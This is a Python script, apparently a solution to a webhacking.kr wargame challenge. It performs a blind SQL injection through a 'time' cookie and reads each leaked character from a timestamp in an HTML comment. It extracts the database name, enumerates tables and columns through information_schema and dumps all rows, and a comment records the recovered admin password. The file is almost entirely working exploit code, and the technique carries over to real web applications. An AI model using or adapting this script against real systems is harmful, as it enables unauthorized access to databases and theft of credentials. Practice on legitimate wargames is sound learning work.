from urllib.request import urlopen, Request
from bs4 import BeautifulSoup, Comment
from datetime import datetime

URL = "https://webhacking.kr/challenge/web-02/"
#db = "chall2"
#tables =  ["admin_area_pw", "log"]
#columns = { tables[0]: ["pw"] , tables[1]: ["ip", "time"]}
## admin password: admin_area_pw.pw[0]: kudos_to_beistlab

# leak database
i = 1
db = "" # "chall2"
while True:
    headers = {"Cookie" : f"time=ORD(SUBSTR(DATABASE(), {i}, 1)); PHPSESSID=r1qimjd9fumaijob9drj3cjvq3"}
    r = Request(URL, headers=headers, method="GET")
    with urlopen(r) as response:
        res = response.read().decode()
        soup = BeautifulSoup(res, "html.parser")
        try: 
            time = datetime.strptime(soup.find_all(string=lambda text: isinstance(text, Comment))[0].strip("\n"), "%Y-%m-%d %H:%M:%S")
        except ValueError:
            continue
        val = time.minute * 60 + time.second
        if val == 0:
            print()
            break
        db += chr(val)
        print(f"\r[+] database: {db}",end="")
    i += 1

# enumerate tables
i = 1
table = ""
tables = [] # ["admin_area_pw", "log"]
while True:
    headers = {"Cookie" : f"time=ORD(SUBSTR((SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema = '{db}'), {i}, 1));"}
    headers["Cookie"] += "; PHPSESSID=r1qimjd9fumaijob9drj3cjvq3"
    r = Request(URL, headers=headers, method="GET")
    with urlopen(r) as response:
        res = response.read().decode()
        soup = BeautifulSoup(res, "html.parser")
        try: 
            time = datetime.strptime(soup.find_all(string=lambda text: isinstance(text, Comment))[0].strip("\n"), "%Y-%m-%d %H:%M:%S")
        except ValueError:
            continue
        val = time.minute * 60 + time.second
        if val == 0:
            print()
            break
        elif val == ord(','):
            print()
            tables.append(table)
            table = ""
        else:
            table += chr(val)
            print(f"\r[+] table: {table}",end="")
    i += 1

# enumerate columns for each table
columns = {} # { tables[0]: ["pw"] , tables[1]: ["ip", "time"]}
for t in tables:
    print(f"\n[*] Enumerating columns for table: {t}")
    i = 1
    columns[t] = []
    column = ""
    while True:
        headers = {"Cookie" : f"time=ORD(SUBSTR((SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_schema = '{db}' AND table_name = '{t}'), {i}, 1));"}
        headers["Cookie"] += "; PHPSESSID=r1qimjd9fumaijob9drj3cjvq3"
        r = Request(URL, headers=headers, method="GET")
        with urlopen(r) as response:
            res = response.read().decode()
            soup = BeautifulSoup(res, "html.parser")
            try:
                time = datetime.strptime(soup.find_all(string=lambda text: isinstance(text, Comment))[0].strip("\n"), "%Y-%m-%d %H:%M:%S")
            except ValueError:
                continue
            val = time.minute * 60 + time.second
            if val == 0:
                print()
                break
            elif val == ord(','):
                print()
                columns[t].append(column)
                column = ""
            else:
                column += chr(val)
                print(f"\r[+] column: {column}",end="")
        i += 1

# dump values for each column of each table
data = {}
for t in tables:
    data[t] = {}
    for c in columns[t]:
        print(f"\n[*] Dumping values for {t}.{c}")
        data[t][c] = []
        row = 0
        while True:
            i = 1
            value = ""
            while True:
                headers = {"Cookie" : f"time=ORD(SUBSTR((SELECT {c} FROM {db}.{t} LIMIT {row}, 1), {i}, 1));"}
                headers["Cookie"] += "; PHPSESSID=r1qimjd9fumaijob9drj3cjvq3"
                r = Request(URL, headers=headers, method="GET")
                with urlopen(r) as response:
                    res = response.read().decode()
                    soup = BeautifulSoup(res, "html.parser")
                    try:
                        time = datetime.strptime(soup.find_all(string=lambda text: isinstance(text, Comment))[0].strip("\n"), "%Y-%m-%d %H:%M:%S")
                    except ValueError:
                        continue
                    val = time.minute * 60 + time.second
                    if val == 0:
                        break
                    value += chr(val)
                    print(f"\r[+] {t}.{c}[{row}]: {value}",end="")
                i += 1
            if value == "":
                print()
                break
            data[t][c].append(value)
            print()
            row += 1
